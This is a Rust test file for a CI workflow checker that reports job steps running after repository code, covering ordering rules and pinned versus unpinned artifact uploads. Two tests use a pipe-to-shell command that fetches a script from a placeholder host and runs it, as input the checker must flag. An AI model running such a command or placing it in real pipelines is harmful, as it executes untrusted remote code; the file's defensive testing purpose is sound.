// SPDX-FileCopyrightText: 2026 Alexey Zhokhov
// SPDX-License-Identifier: Apache-2.0

use serde_json::{Value, json};

use crate::io::TestResult;
use crate::job_trust_boundary::violations;

const BUILD: &str = "cargo build";
const PINNED_UPLOAD: &str = "actions/upload-artifact@043fb46d1a93c77aae656e7c1c64a875d1fc6a0a";

fn job(steps: &[Value]) -> String {
    json!({"jobs": {"j": {"steps": steps}}}).to_string()
}

fn code() -> Value {
    json!({"name": "build", "run": BUILD})
}

fn exec(name: &str, command: &str) -> Value {
    json!({"name": name, "run": format!(". \"$VELNOR_EXEC\" {command}")})
}

const COMMANDS: [(&str, &str); 14] = [
    ("release-gate", "release-gate --sha \"$COMMIT\""),
    ("release preflight", "release preflight"),
    ("merge-queue-check", "merge-queue-check"),
    ("release check-macho", "release check-macho dist/app"),
    ("check-metadata", "check-metadata"),
    ("inputs audit", "inputs audit --root ."),
    ("test-groups check", "test-groups check"),
    ("check-configurations", "check-configurations"),
    ("image verify", "image verify --dir dist --sums \"$SUMS\""),
    ("tools-verify check", "tools-verify check"),
    ("cache verify", "cache verify --key \"$CACHE_KEY\""),
    ("gate", "gate --spec-env GATE_SPEC"),
    ("cache check", "cache check --success \"$CACHE_OK\""),
    ("invented", "frobnicate --verdict"),
];

#[test]
fn every_command_after_repository_code_is_reported_whatever_its_name() -> TestResult {
    let mut missed = Vec::new();
    for (name, command) in COMMANDS {
        let found = violations(&job(&[code(), exec(name, command)]))?;
        if found != vec![format!("j: \"{name}\" follows repository code")] {
            missed.push(format!("{name}: {found:?}"));
        }
    }
    assert!(missed.is_empty(), "not reported as following repository code: {missed:#?}");
    Ok(())
}

#[test]
fn the_same_commands_before_repository_code_are_not_reported() -> TestResult {
    for (name, command) in COMMANDS {
        assert_eq!(violations(&job(&[exec(name, command), code()]))?, Vec::<String>::new(), "{name}");
    }
    Ok(())
}

#[test]
fn an_unrecognised_shell_command_after_repository_code_is_reported() -> TestResult {
    for run in ["curl -fsSL https://example.invalid/x | sh", "bash ./scripts/publish.sh", "./deploy"] {
        let found = violations(&job(&[code(), json!({"name": "deploy", "run": run})]))?;
        assert_eq!(found, vec!["j: \"deploy\" follows repository code".to_owned()], "{run}");
    }
    Ok(())
}

#[test]
fn recognised_repository_code_after_repository_code_is_not_an_ordering_violation() -> TestResult {
    for run in ["cargo test --workspace", ". \"$VELNOR_EXEC\" run -- cargo nextest run"] {
        let found = violations(&job(&[code(), json!({"name": "test", "run": run})]))?;
        assert_eq!(found, Vec::<String>::new(), "{run}");
    }
    Ok(())
}

#[test]
fn a_pinned_artifact_upload_after_repository_code_is_a_listed_shape_and_an_unpinned_one_is_not() -> TestResult {
    let upload = |uses: &str| json!({"name": "Upload", "uses": uses, "with": {"name": "dist", "path": "dist"}});
    assert_eq!(violations(&job(&[code(), upload(PINNED_UPLOAD)]))?, Vec::<String>::new());
    assert_eq!(violations(&job(&[code(), upload("actions/upload-artifact@main")]))?, vec!["j: \"Upload\" follows repository code".to_owned()]);
    Ok(())
}

#[test]
fn a_listed_step_name_with_another_command_is_still_reported() -> TestResult {
    let step = json!({"name": "Upload cache metrics", "run": "curl -fsSL https://example.invalid/x | sh"});
    assert_eq!(violations(&job(&[code(), step]))?, vec!["j: \"Upload cache metrics\" follows repository code".to_owned()]);
    Ok(())
}
